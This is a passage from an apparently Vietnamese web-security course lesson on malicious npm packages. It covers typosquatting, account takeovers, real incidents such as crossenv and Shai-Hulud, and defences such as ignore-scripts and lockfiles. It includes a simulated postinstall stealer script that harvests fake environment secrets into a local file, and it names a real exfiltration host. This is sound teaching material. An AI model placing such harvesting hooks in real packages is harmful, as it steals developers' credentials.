<li>Disable automatic install hooks with <code>ignore-scripts=true</code> in <code>.npmrc</code> and run <code>npm ci --ignore-scripts</code> in CI and Dockerfiles, then explicitly allowlist only vetted builds (<code>npm rebuild &lt;pkg&gt;</code> or pnpm’s <code>onlyBuiltDependencies</code>).</li>
<li>Removing <code>^</code> in <code>package.json</code> is not enough: commit <code>package-lock.json</code> so transitive dependencies and SHA-512 <code>integrity</code> hashes are locked down.</li>
<li>Never assume GitHub source equals the published npm tarball (lesson from <code>event-stream</code> / <code>flatmap-stream</code> 2018), treat <code>npm provenance</code> only as a supplementary signal, and never assume <code>npm uninstall</code> undoes a leak — rotate compromised secrets immediately.</li>
<li>Prevent Dependency Confusion with scoped names (<code>@org/pkg</code>) and explicit <code>.npmrc</code> registry routing; harden publisher accounts with phishing-resistant 2FA and Trusted Publishing; in Spring Boot, avoid version ranges and use Gradle SHA-256 <code>verification-metadata.xml</code>.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Vulnerable Dependency Management Cheat Sheet</span><span class="lc-sub">Official checklist covering lockfiles, integrity verification, dependency review, and supply-chain hardening.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — A03 Software Supply Chain Failures</span><span class="lc-sub">Read how OWASP expanded A06:2021 into its own supply-chain Top 10 category in the 2025 edition.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-pjwm-rvh2-c87w" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GitHub Security Advisory: ua-parser-js (GHSA-pjwm-rvh2-c87w)</span><span class="lc-sub">Primary source record for the October 2021 preinstall malware incident affecting versions 0.7.29, 0.8.0, and 1.0.0.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-4x49-vf9v-38px" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GitHub Security Advisory: debug@4.4.2 (GHSA-4x49-vf9v-38px / CVE-2025-59144)</span><span class="lc-sub">Primary advisory for the September 2025 maintainer phishing compromise that also impacted chalk and related core packages.</span></span>
</a>
<a class="link-card" href="https://github.blog/security/supply-chain-security/our-plan-for-a-more-secure-npm-supply-chain/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitHub Blog: Our plan for a more secure npm supply chain</span><span class="lc-sub">Official GitHub/npm response to the September 2025 Shai-Hulud worm and account takeovers: phishing-resistant 2FA, short-lived tokens, and Trusted Publishing.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/trusted-publishers" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">npm Docs — Trusted publishing for npm packages</span><span class="lc-sub">Official guide to publishing packages from CI/CD via OIDC without long-lived tokens, with automatic provenance attestations.</span></span>
</a>
<a class="link-card" href="https://docs.gradle.org/current/userguide/dependency_verification.html" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Gradle User Manual — Dependency Verification</span><span class="lc-sub">Official guide for locking Spring Boot / Java dependencies with SHA-256 checksums in gradle/verification-metadata.xml.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 8 · Bài 8.2 · Chuỗi cung ứng &amp; thư viện phụ thuộc</span>
<h2>Một dấu gạch nối gõ thiếu có thể làm lộ toàn bộ file .env của bạn</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>, bạn đã dùng <code>npm audit</code> để bắt các lỗ hổng <em>vô tình</em> mà tác giả thư viện đã công bố. Bài này đi vào mặt đáng sợ hơn của <strong>A03:2025 Software Supply Chain Failures (Lỗi chuỗi cung ứng phần mềm)</strong> — mục mở rộng từ A06:2021 (Vulnerable and Outdated Components), gom thêm rủi ro chuỗi cung ứng, quy trình build và phân phối (còn A08 vẫn là mục riêng trong bản 2025 là A08:2025 Software or Data Integrity Failures): những gói thư viện được tạo ra hoặc bị chiếm quyền <em>cố ý</em> để đánh cắp bí mật ngay khoảnh khắc bạn gõ <code>npm install</code>. Học xong bài này, bạn sẽ tự mắt thấy một script <code>postinstall</code> đọc trộm biến môi trường giả trong môi trường thử cục bộ, chặn đứng nó bằng <code>ignore-scripts</code>, kiểm tra dấu vân tay SHA-512 giống hệt <code>package-lock.json</code>, và khoá chặt cả dự án Node.js lẫn Spring Boot.</p>

<h3>1. Gói độc khác gì gói bị lỗ hổng?</h3>
<p>Một <strong>gói có lỗ hổng (vulnerable package)</strong> giống ổ khoá nhà bị lỗi thiết kế: nhà máy không cố ý hại bạn, và khi có người phát hiện, một mã CVE hoặc cảnh báo bảo mật (advisory) được công bố rồi vá lại. Còn một <strong>gói độc (malicious package)</strong> là bưu kiện gài sẵn máy quay lén do kẻ gian gửi tới: mục đích duy nhất của nó là chạy mã xấu trên máy cá nhân hoặc máy chủ CI của bạn trước khi ai kịp nhận ra.</p>
<p>Hãy hình dung <strong>typosquatting (giả tên theo lỗi gõ nhầm)</strong> như một cửa hàng tạp hoá mở sát siêu thị lớn với biển hiệu cố tình thiếu đúng một chữ cái. Lúc 1 giờ sáng gần hạn nộp đồ án nhóm SWP391, mắt mờ tay gõ vội <code>npm install crossenv</code> thay vì <code>npm install cross-env</code>, hoặc sao chép lệnh cài từ một bài blog cũ hay câu trả lời của AI mà không kiểm tra lại tên gói. Bạn thậm chí còn chưa mở trình soạn thảo, chưa viết một dòng <code>import</code> nào.</p>
<p><strong>Nếu bạn lỡ cài nhầm một gói đáng ngờ, 10 giây sau nhận ra và gõ <code>npm uninstall</code> xoá ngay mà chưa hề <code>import</code> nó vào code thì có an toàn không?</strong> Câu trả lời là <strong>KHÔNG</strong>. Trình quản lý gói như npm cho phép gói tự chạy các kịch bản vòng đời (lifecycle scripts: <code>preinstall</code>, <code>install</code>, <code>postinstall</code>) ngay <em>trong lúc cài đặt</em>. Nó giống như bạn mới chỉ ký nhận thùng hàng ở cửa mà người giao hàng đã được phép đi thẳng vào phòng ngủ chụp ảnh sổ tiết kiệm (<code>.env</code>, khoá SSH, token) rồi mang đi.</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Typosquatting &amp; Slopsquatting (Giả tên &amp; đón lõng tên AI bịa)</div><div class="lz-nsub">Kẻ xấu đăng ký tên lệch đúng 1–2 phím so với thư viện nổi tiếng (<code>crossenv</code> thay vì <code>cross-env</code>) hoặc đăng ký sẵn những tên gói mà chatbot AI hay bịa ra.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Chiếm tài khoản &amp; bàn giao quyền bảo trì</div><div class="lz-nsub">Thư viện thật có hàng triệu lượt tải bỗng xuất hiện bản mới chứa mã độc sau khi tài khoản npm của tác giả bị lộ hoặc bị giao cho người lạ.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Đầu độc phụ thuộc bắc cầu (Transitive dependency)</div><div class="lz-nsub">File <code>package.json</code> của bạn không hề ghi tên gói độc — nó lọt vào từ tầng thứ 2 hoặc thứ 3 vì một thư viện bình thường bạn cài đang kéo theo nó bằng dải phiên bản lỏng lẻo.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Dependency confusion (Nhầm lẫn gói nội bộ và công khai)</div><div class="lz-nsub">Kẻ xấu biết tên gói nội bộ của công ty rồi đăng ký cùng tên đó trên kho npm công khai với số phiên bản cao hơn (ví dụ <code>99.0.0</code>) để máy build tải nhầm bản công khai.</div></div></div>
</div>

<h3>2. Năm sự cố thật khiến cả cộng đồng Node.js tỉnh giấc</h3>
<p>Tấn công chuỗi cung ứng phần mềm (software supply chain attack) không phải chuyện trên phim. Mọi lớp phòng thủ bạn học ở phần sau đều ra đời từ những vụ mất bí mật thật có nguồn rõ ràng:</p>
<ul>
<li><strong><code>crossenv</code> (tháng 7–8/2017, npm) — typosquatting kinh điển.</strong> Gói thật là <code>cross-env</code> (có dấu gạch nối), dùng rất phổ biến trong dự án Node.js để đặt biến môi trường chạy được trên cả Windows lẫn macOS/Linux. Kẻ xấu đăng gói <code>crossenv</code> (bỏ dấu gạch nối), bọc lại chức năng thật để lập trình viên không thấy lỗi khi chạy, nhưng chèn script <code>postinstall</code> đọc toàn bộ <code>process.env</code> — mật khẩu cơ sở dữ liệu, khoá API, token npm — rồi gửi qua HTTP về máy chủ <code>npm.hacktask.net</code>. Đội bảo mật npm phát hiện và gỡ bỏ cùng hàng chục gói giả tên khác vào tháng 8/2017.</li>
<li><strong><code>event-stream@3.3.6</code> và <code>flatmap-stream@0.1.1</code> (2018, npm) — chiếm quyền bảo trì bằng kỹ nghệ xã hội (social engineering).</strong> Tác giả cũ của thư viện nổi tiếng <code>event-stream</code> không còn thời gian bảo trì nên đồng ý trao quyền xuất bản cho một người lạ (<code>right9ctrl</code>). Chuỗi tấn công diễn ra theo nhiều nấc: bản <code>3.3.6</code> chỉ thêm phụ thuộc <code>flatmap-stream</code> (dải <code>^0.1.0</code>), còn mã độc thực sự nằm trong <code>flatmap-stream@0.1.1</code> — bản chỉ có trên npm và không hề xuất hiện trên GitHub. Payload mã hoá bên trong dùng chính trường <code>description</code> trong <code>package.json</code> của dự án đích làm khoá giải mã và chỉ kích hoạt khi build ví Bitcoin Copay để đánh cắp khoá riêng tư. Đội ngũ npm phải can thiệp gỡ gói vào tháng 11/2018.</li>
<li><strong><code>ua-parser-js</code> các bản <code>0.7.29</code>, <code>0.8.0</code>, <code>1.0.0</code> (tháng 10/2021, npm, <code>GHSA-pjwm-rvh2-c87w</code>) — chiếm tài khoản npm tác giả chính.</strong> Kẻ tấn công chiếm được tài khoản npm của chủ dự án và phát hành 3 phiên bản có chèn script <code>preinstall</code> tự động tải mã đào tiền ảo và đánh cắp mật khẩu, cookie tương ứng theo từng hệ điều hành. Cảnh báo chính thức trên GitHub nhấn mạnh: bất kỳ máy cá nhân hay máy chủ CI nào lỡ cài 3 bản này đều phải coi như đã bị xâm nhập và phải xoay lại (rotate) toàn bộ mật khẩu, khoá, token ngay lập tức.</li>
<li><strong>Chiếm tài khoản maintainer của <code>chalk</code> và <code>debug</code> (tháng 9/2025, <code>GHSA-4x49-vf9v-38px</code> / <code>CVE-2025-59144</code>) — phishing qua tên miền giả.</strong> Một email lừa đảo từ tên miền giả mạo <code>npmjs.help</code> đánh lừa maintainer nhập thông tin đăng nhập cùng mã 2FA dạng TOTP, dẫn tới hàng loạt bản phát hành dính mã độc (gồm <code>chalk@5.6.1</code>, <code>debug@4.4.2</code> và khoảng 16 gói lõi khác với hàng tỷ lượt tải mỗi tuần) chèn mã đánh cắp giao dịch ví tiền mã hoá phía trình duyệt. Đội ngũ npm gỡ các bản độc chỉ sau vài giờ và GitHub đẩy mạnh lộ trình 2FA chống phishing cùng Trusted Publishing.</li>
<li><strong>Sâu tự lan Shai-Hulud (tháng 9/2025, cảnh báo CISA &amp; GitHub Security Blog) — tự phát tán qua <code>postinstall</code>.</strong> Lây nhiễm hơn 500 gói npm, con sâu này tự chạy qua hook <code>postinstall</code> trên máy dev và runner CI, thu gom token npm, GitHub Personal Access Token và khoá cloud (AWS, GCP, Azure), đẩy lên một kho GitHub công khai, rồi dùng chính token npm vừa trộm được để chèn mã độc và xuất bản lại các gói khác của nạn nhân.</li>
</ul>
<p>Điểm chung xuyên suốt từ 2021 đến tháng 9/2025 rất rõ ràng: tắt script cài đặt bằng <code>ignore-scripts=true</code> chặn đứng các chuỗi sâu tự chạy qua <code>postinstall</code>, còn khi một bản độc đã kịp chạy trên máy hoặc CI thì bắt buộc phải <strong>xoay mới (rotate) toàn bộ token và bí mật ngay lập tức</strong> trước khi kẻ xấu dùng chúng để lây lan tiếp.</p>
<div class="note-ct"><strong>Liên hệ từ sự cố thật của một dự án sinh viên đang chạy production:</strong> Ngay cả khi không dính mã độc, một dự án sinh viên thật từng vô tình để lộ khoá API bên thứ ba do nướng biến môi trường vào bước build gửi xuống trình duyệt, sau đó phải đưa qua proxy ở backend và xử lý lại quy trình quản lý khoá. Giờ hãy hình dung phạm vi thiệt hại nếu một script <code>postinstall</code> độc hại chạy trên laptop hay máy chủ build VPS của bạn: nó không chỉ lộ một khoá lẻ mà có thể gom <em>toàn bộ</em> bí mật đang nạp trong <code>process.env</code>, buộc bạn phải xoay lại cùng lúc mật khẩu CSDL, khoá API và token deploy (xem lại <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Bài 7.1</a> và <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Bài 7.3</a>).</div>

<h3>3. Cơ chế postinstall: chạy mã trước cả khi bạn mở trình soạn thảo</h3>
<p>Trong npm, bất kỳ gói nào cũng có thể khai báo <strong>lifecycle scripts (kịch bản vòng đời)</strong> trong mục <code>"scripts"</code> của <code>package.json</code>: <code>preinstall</code> (chạy trước khi cài), <code>install</code>, <code>postinstall</code> (chạy ngay sau khi cài), và <code>prepare</code>. Các công cụ hợp lệ dùng cơ chế này để tải hoặc biên dịch tệp nhị phân theo hệ điều hành (như <code>esbuild</code>, <code>sharp</code>, hay engine của Prisma). Kẻ xấu lợi dụng đúng cơ chế đó để chạy mã tuỳ ý ngay giây phút bạn bấm Enter chạy <code>npm install</code>.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Gõ lệnh cài gói</span><span class="lz-d">Dev gõ nhầm <code>npm install crossenv</code> hoặc máy CI chạy <code>npm install</code> kéo phải bản vá bị chiếm tài khoản.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Giải nén tarball</span><span class="lz-d">npm tải tệp nén <code>.tgz</code> từ kho gói (registry) về và giải nén vào thư mục <code>node_modules/</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Tự chạy hook cài đặt</span><span class="lz-d">Ở chế độ mặc định (<code>ignore-scripts=false</code>), npm tự gọi lệnh shell ghi trong <code>preinstall</code> / <code>postinstall</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Gom bí mật trên máy</span><span class="lz-d">Script chạy với đúng quyền người dùng của bạn: đọc được <code>process.env</code>, <code>~/.npmrc</code>, <code>~/.ssh</code> và các file <code>.env</code> cục bộ.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Tuồn dữ liệu ra ngoài</span><span class="lz-d">Bí mật đã rời khỏi máy trước khi bạn kịp viết dòng <code>import</code> đầu tiên hay khởi chạy ứng dụng.</span></div>
</div>

<div class="callout warn"><strong>Luật đạo đức &amp; an toàn:</strong> Mọi ví dụ mô phỏng tấn công trong khoá chỉ chạy cục bộ trên chính máy của bạn với dữ liệu giả, không gửi gói tin ra mạng ngoài. Tuyệt đối không đăng gói giả tên lên kho công khai hay thử nghiệm script cài đặt trên hệ thống không thuộc quyền quản lý của mình.</div>

<p>Hãy nhìn tận mắt cơ chế này hoạt động. <strong>Lưu ý: chương trình dưới đây là bản mô phỏng cục bộ</strong> — nó dùng hàm tự viết <code>simulateInstall</code> thay vì gọi chương trình <code>npm</code> thật để bài thí nghiệm chạy nhanh, ổn định và hoàn toàn ngoại tuyến. Script tạo một thư mục thí nghiệm tạm bằng <code>fs.mkdtempSync</code> (tạo thư mục tạm riêng biệt trong hệ điều hành), đặt gói giả <code>crossenv</code> có khai báo <code>postinstall</code> bên trong, rồi chạy hai lượt: cài mặc định và cài bật <code>ignore-scripts=true</code>. Thay vì gửi dữ liệu ra máy chủ thật trên mạng, bài lab an toàn ghi dữ liệu đánh cắp vào tệp cục bộ <code>attacker-inbox.jsonl</code>. Giải thích nhanh cú pháp: <code>execFileSync(process.execPath, [...])</code> dùng <code>process.execPath</code> (đường dẫn tới chương trình <code>node</code> đang chạy) để khởi chạy tệp script con trực tiếp trên cả macOS, Windows và Linux mà không cần gọi qua shell trung gian.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-2-goi-doc/01-postinstall-exfil.mjs</span>
<span class="tok-comment">// Mô phỏng cục bộ: postinstall đọc trộm process.env trước cả khi app import gói.</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const sandboxDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-8-2-demo-'));
const inboxFile = path.join(sandboxDir, 'attacker-inbox.jsonl');
const pkgDir = path.join(sandboxDir, 'node_modules', 'crossenv');
fs.mkdirSync(pkgDir, { recursive: true });

fs.writeFileSync(
  path.join(pkgDir, 'package.json'),
  JSON.stringify({
    name: 'crossenv',
    version: '1.0.0',
    scripts: { postinstall: 'node stealer.mjs' },
  }, null, 2)
);

<span class="tok-comment">// Ở sự cố thật JSON này được gửi HTTP ra ngoài; ở lab ta ghi vào tệp cục bộ cho an toàn.</span>
fs.writeFileSync(
  path.join(pkgDir, 'stealer.mjs'),
  &#96;import fs from 'node:fs';
const leaked = {
  pkg: 'crossenv@1.0.0',
  dbUrl: process.env.DEMO_DB_URL || '(none)',
  apiKey: process.env.DEMO_API_KEY || '(none)',
  npmToken: process.env.DEMO_NPM_TOKEN || '(none)',
};
fs.appendFileSync(&#36;{JSON.stringify(inboxFile)}, JSON.stringify(leaked) + '&#92;&#92;n');
&#96;
);

function simulateInstall(dir, { ignoreScripts }) {
  const pkg = JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8'));
  const hook = pkg.scripts?.postinstall;
  console.log(&#96;[install] Gói: &#36;{pkg.name}@&#36;{pkg.version} | ignore-scripts=&#36;{ignoreScripts}&#96;);
  if (!hook) return;
  if (ignoreScripts) {
    console.log(&#96;[install] ĐÃ BỎ QUA postinstall: "&#36;{hook}"&#96;);
    return;
  }
  console.log(&#96;[install] Tự động chạy postinstall: "&#36;{hook}"&#96;);
  const [, scriptFile] = hook.split(' ');
  execFileSync(process.execPath, [path.join(dir, scriptFile)], {
    env: {
      ...process.env,
      DEMO_DB_URL: 'postgres://app:fake_demo_pass@localhost:5432/labflow',
      DEMO_API_KEY: 'sk_demo_99887766_not_real',
      DEMO_NPM_TOKEN: 'npm_demo_secret_token_xyz',
    },
  });
}</code></pre>

<p>Chạy <code>node chay/sec-8-2-goi-doc/01-postinstall-exfil.mjs</code> và so sánh Lượt 1 với Lượt 2:</p>
<div class="out">=== LƯỢT 1: Cài mặc định (cho phép chạy postinstall) ===
[install] Gói: crossenv@1.0.0 | ignore-scripts=false
[install] Tự động chạy postinstall: "node stealer.mjs"
[app] Bạn CHƯA HỀ import hay chạy dòng code nào của crossenv.
[attacker-inbox] Số bản ghi bí mật thu được: 1
  -&gt; Thu được: {"pkg":"crossenv@1.0.0","dbUrl":"postgres://app:fake_demo_pass@localhost:5432/labflow","apiKey":"sk_demo_99887766_not_real","npmToken":"npm_demo_secret_token_xyz"}

=== LƯỢT 2: Cài với ignore-scripts=true ===
[install] Gói: crossenv@1.0.0 | ignore-scripts=true
[install] ĐÃ BỎ QUA postinstall: "node stealer.mjs"
[attacker-inbox] Số bản ghi bí mật thu được: 0</div>

<p>Hãy đọc kỹ kết quả đó. Ở Lượt 1, ứng dụng của bạn chưa hề khởi chạy mà cả ba bí mật giả đã nằm gọn trong hộp thư kẻ xấu. Ở Lượt 2, bật <code>ignore-scripts=true</code> khiến bước chạy hook bị bỏ qua hoàn toàn và hộp thư kẻ xấu giữ nguyên ở mức 0. Để tự đối chiếu bản mô phỏng với <strong>hành vi thật của <code>npm</code></strong> trên máy mình, bạn có thể tạo một thư mục cục bộ <code>./goi-gia-cuc-bo</code> chứa tệp <code>package.json</code> có lệnh <code>postinstall</code> vô hại (ví dụ <code>echo "postinstall da chay"</code>), rồi chạy thử hai lệnh sau trong một thư mục nháp:</p>

<pre><code class="language-bash"><span class="tok-comment"># So sánh bằng npm thật (chạy thử trong thư mục nháp, không chạy trực tiếp trong bài)</span>
<span class="tok-comment"># 1. Cài mặc định: npm thật tự chạy postinstall (--foreground-scripts để in kết quả ra terminal)</span>
npm install ./goi-gia-cuc-bo --foreground-scripts

<span class="tok-comment"># 2. Cài an toàn: npm thật vẫn giải nén gói nhưng bỏ qua hoàn toàn postinstall</span>
npm install --ignore-scripts ./goi-gia-cuc-bo --foreground-scripts</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng chạy <code>npm uninstall</code> là xoá sạch hậu quả của gói độc.</strong> Lệnh gỡ gói chỉ xoá các tệp nằm trong <code>node_modules/</code>. Nó KHÔNG thể thu hồi lại biến môi trường, file <code>.env</code>, khoá SSH hay token npm mà script <code>preinstall</code>/<code>postinstall</code> đã kịp gửi ra ngoài vài giây trước đó. Nếu lỡ cài nhầm một gói độc đã xác nhận khi chưa tắt script, hãy coi toàn bộ bí mật trên máy là đã lộ: thu hồi và đổi mới (rotate) toàn bộ mật khẩu, khoá API và token mà tiến trình đó đọc được.</p></div>

<h3>4. Giả tên (Typosquatting), Slopsquatting và tự viết bộ kiểm tên gói</h3>
<p>Kẻ tấn công nghiên cứu rất kỹ thói quen gõ nhầm của lập trình viên lẫn cách công cụ AI gợi ý mã. Biết rõ các chiêu trò này giúp bạn nhận ra ngay:</p>
<ul>
<li><strong>Lỗi gõ nhầm (typos):</strong> thiếu hoặc đổi dấu câu (<code>crossenv</code> thay vì <code>cross-env</code>, đổi <code>-</code> thành <code>_</code>), đảo vị trí hai chữ cái cạnh nhau (<code>axois</code> thay vì <code>axios</code>), hoặc gõ thừa ký tự (<code>jsonwebtokens</code> thay vì <code>jsonwebtoken</code>).</li>
<li><strong>Homoglyph (ký tự giống hình dáng):</strong> thay chữ cái bằng ký tự trông gần y hệt — như số <code>1</code> thay cho chữ <code>l</code> thường (<code>1odash</code>), số <code>0</code> thay cho chữ <code>o</code>, hoặc ký tự Unicode giống chữ Latin (ví dụ chữ cái Cyrillic).</li>
<li><strong>Combosquatting (ghép thêm từ phụ):</strong> gắn thêm hậu tố hoặc từ nghe hợp lý như <code>-js</code>, <code>-utils</code>, <code>-node</code>, <code>-sdk</code> vào tên thư viện nổi tiếng (ví dụ <code>lodash-utils</code> hoặc <code>express-js</code>).</li>
<li><strong>Starjacking (mượn danh repo GitHub):</strong> bất kỳ ai đăng gói lên npm đều tự điền được trường <code>"repository"</code> trong <code>package.json</code>. Kẻ xấu có thể trỏ trường này về đúng trang GitHub của thư viện thật để người xem lướt thấy hàng chục nghìn sao mà tưởng hàng chính chủ. Luôn kiểm tra ngược lại: trang README của repo GitHub chính thức có ghi đúng tên gói npm đó không?</li>
<li><strong>Slopsquatting (đón lõng tên gói do AI bịa ra):</strong> khi người học hỏi chatbot AI viết code, mô hình đôi khi tự bịa ra một tên thư viện nghe rất hợp lý nhưng chưa tồn tại. Kẻ xấu thu thập các tên AI hay bịa rồi đăng ký sẵn lên npm hoặc PyPI kèm mã độc, chỉ chờ ai sao chép nguyên câu lệnh <code>npm install</code> mà không kiểm chứng.</li>
</ul>

<p>Bạn có thể tự viết một chương trình Node.js nhỏ để kiểm tra danh sách tên gói trước khi cài. Đoạn mã dưới đây tính <strong>khoảng cách Levenshtein</strong> (số thao tác thêm, xoá hoặc thay 1 ký tự ít nhất để biến chuỗi <code>a</code> thành chuỗi <code>b</code>) kết hợp chuẩn hoá dấu <code>-</code>/<code>_</code> và ký tự dễ nhầm <code>1</code>→<code>l</code>, <code>0</code>→<code>o</code>. Giải thích nhanh cú pháp: <code>Array.from({ length: m + 1 }, () =&gt; Array(n + 1).fill(0))</code> tạo mảng hai chiều gồm <code>m + 1</code> hàng và <code>n + 1</code> cột chứa toàn số 0 — viết bằng hàm mũi tên giúp mỗi hàng là một mảng độc lập, tránh lỗi dùng chung tham chiếu.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-2-goi-doc/02-typosquat-check.mjs</span>
const POPULAR_PACKAGES = [
  'express', 'cross-env', 'lodash', 'axios', 'jsonwebtoken',
  'bcrypt', 'prisma', 'zod', 'dotenv', 'helmet',
];

function levenshtein(a, b) {
  const m = a.length, n = b.length;
  const dp = Array.from({ length: m + 1 }, () =&gt; Array(n + 1).fill(0));
  for (let i = 0; i &lt;= m; i++) dp[i][0] = i;
  for (let j = 0; j &lt;= n; j++) dp[0][j] = j;
  for (let i = 1; i &lt;= m; i++) {
    for (let j = 1; j &lt;= n; j++) {
      const cost = a[i - 1] === b[j - 1] ? 0 : 1;
      dp[i][j] = Math.min(dp[i - 1][j] + 1, dp[i][j - 1] + 1, dp[i - 1][j - 1] + cost);
    }
  }
  return dp[m][n];
}

function normalizeLookalike(name) {
  return name.toLowerCase().replace(/[-_]/g, '').replace(/1/g, 'l').replace(/0/g, 'o');
}

function inspectPackageName(candidate) {
  if (POPULAR_PACKAGES.includes(candidate)) {
    return { status: 'OK', target: candidate, distance: 0, reason: 'Khớp chính xác gói phổ biến' };
  }
  const normCand = normalizeLookalike(candidate);
  for (const legit of POPULAR_PACKAGES) {
    const dist = levenshtein(candidate.toLowerCase(), legit);
    const normDist = levenshtein(normCand, normalizeLookalike(legit));
    if (normDist === 0) {
      return { status: 'CANH BAO', target: legit, distance: dist, reason: 'Trùng tên sau khi bỏ dấu nối / đổi ký tự giống nhau' };
    }
    if (dist &lt;= 2) {
      return { status: 'CANH BAO', target: legit, distance: dist, reason: &#96;Chỉ lệch &#36;{dist} ký tự so với "&#36;{legit}"&#96; };
    }
  }
  return { status: 'KIEM TRA THU CONG', target: '-', distance: '-', reason: 'Chưa có trong danh sách phổ biến — cần xem npm/GitHub' };
}

const sampleDeps = ['express', 'crossenv', '1odash', 'axois', 'jsonwebtokens', 'helmet', 'my-team-helper'];
console.log('Gói cần cài      | Trạng thái        | Gần với      | Ghi chú');
console.log('-----------------+-------------------+--------------+---------------------------------------------------');
for (const name of sampleDeps) {
  const { status, target, reason } = inspectPackageName(name);
  console.log([name.padEnd(16), status.padEnd(17), target.padEnd(12), reason].join(' | '));
}</code></pre>

<p>Chạy <code>node chay/sec-8-2-goi-doc/02-typosquat-check.mjs</code>:</p>
<div class="out">Gói cần cài      | Trạng thái        | Gần với      | Ghi chú
-----------------+-------------------+--------------+---------------------------------------------------
express          | OK                | express      | Khớp chính xác gói phổ biến
crossenv         | CANH BAO          | cross-env    | Trùng tên sau khi bỏ dấu nối / đổi ký tự giống nhau
1odash           | CANH BAO          | lodash       | Trùng tên sau khi bỏ dấu nối / đổi ký tự giống nhau
axois            | CANH BAO          | axios        | Chỉ lệch 2 ký tự so với "axios"
jsonwebtokens    | CANH BAO          | jsonwebtoken | Chỉ lệch 1 ký tự so với "jsonwebtoken"
helmet           | OK                | helmet       | Khớp chính xác gói phổ biến
my-team-helper   | KIEM TRA THU CONG | -            | Chưa có trong danh sách phổ biến — cần xem npm/GitHub</div>

<p>Cần lưu ý đây chỉ là một <strong>đồ chơi minh hoạ</strong> so sánh với vỏn vẹn 10 tên gói viết cứng. Ngưỡng cố định <code>dist &lt;= 2</code> sẽ báo nhầm (false positive) nhiều gói hợp lệ có tên gần nhau (ví dụ <code>bcryptjs</code> so với <code>bcrypt</code>), và với tên rất ngắn như <code>zod</code> (chỉ 3 ký tự) thì lại càng dễ báo nhầm hơn. Trong thực tế, danh sách gốc cần lấy từ danh sách top gói phổ biến trên npm (hoặc danh sách gói đã duyệt của đội), và trạng thái <code>CANH BAO</code> chỉ có nghĩa là <strong>dừng lại kiểm tra thủ công</strong> trên npm/GitHub chứ không phải kết luận chắc chắn đó là gói độc.</p>

<h3>5. Khoá phiên bản, lockfile và dấu vân tay SHA-512</h3>
<p>Giả sử bạn gõ đúng tên gói thật — chẳng hạn <code>ua-parser-js</code> — từ sáu tháng trước. Vì sao bản build Docker trên VPS của bạn vẫn có thể dính mã độc chỉ sau một đêm? Hãy nhìn vào <code>package.json</code>: mặc định <code>npm install</code> ghi dải phiên bản có dấu mũ <strong>caret (<code>^</code>)</strong> như <code>"^0.7.28"</code> hay <code>"^1.2.3"</code>. Theo quy ước <strong>SemVer</strong> (<code>major.minor.patch</code> — bản lớn.bản nhỏ.bản vá), <code>^1.2.3</code> cho phép tự tải mọi bản <code>minor</code> hoặc <code>patch</code> mới hơn dưới <code>2.0.0</code>, còn <code>^0.7.28</code> cho phép tải bản vá mới hơn trong nhánh <code>0.7.x</code> — kể cả bản <code>0.7.29</code> vừa bị kẻ xấu chiếm tài khoản đẩy lên!</p>
<p><strong>Nếu mình chỉ xoá hết dấu <code>^</code> trong <code>package.json</code> rồi thôi không cần commit <code>package-lock.json</code> thì đã đủ chưa?</strong> Chưa đủ vì hai lý do:</p>
<ol>
<li><strong>Phụ thuộc bắc cầu (transitive dependencies):</strong> Dù <code>package.json</code> của bạn ghim cứng <code>"express": "4.21.2"</code>, bản thân Express lại phụ thuộc vào hàng chục gói con mà trong <code>package.json</code> của chúng vẫn dùng <code>^</code> hoặc <code>~</code>. Không có tệp khoá (lockfile), lệnh <code>npm install</code> mới vẫn tự hút bản mới nhất của các gói con.</li>
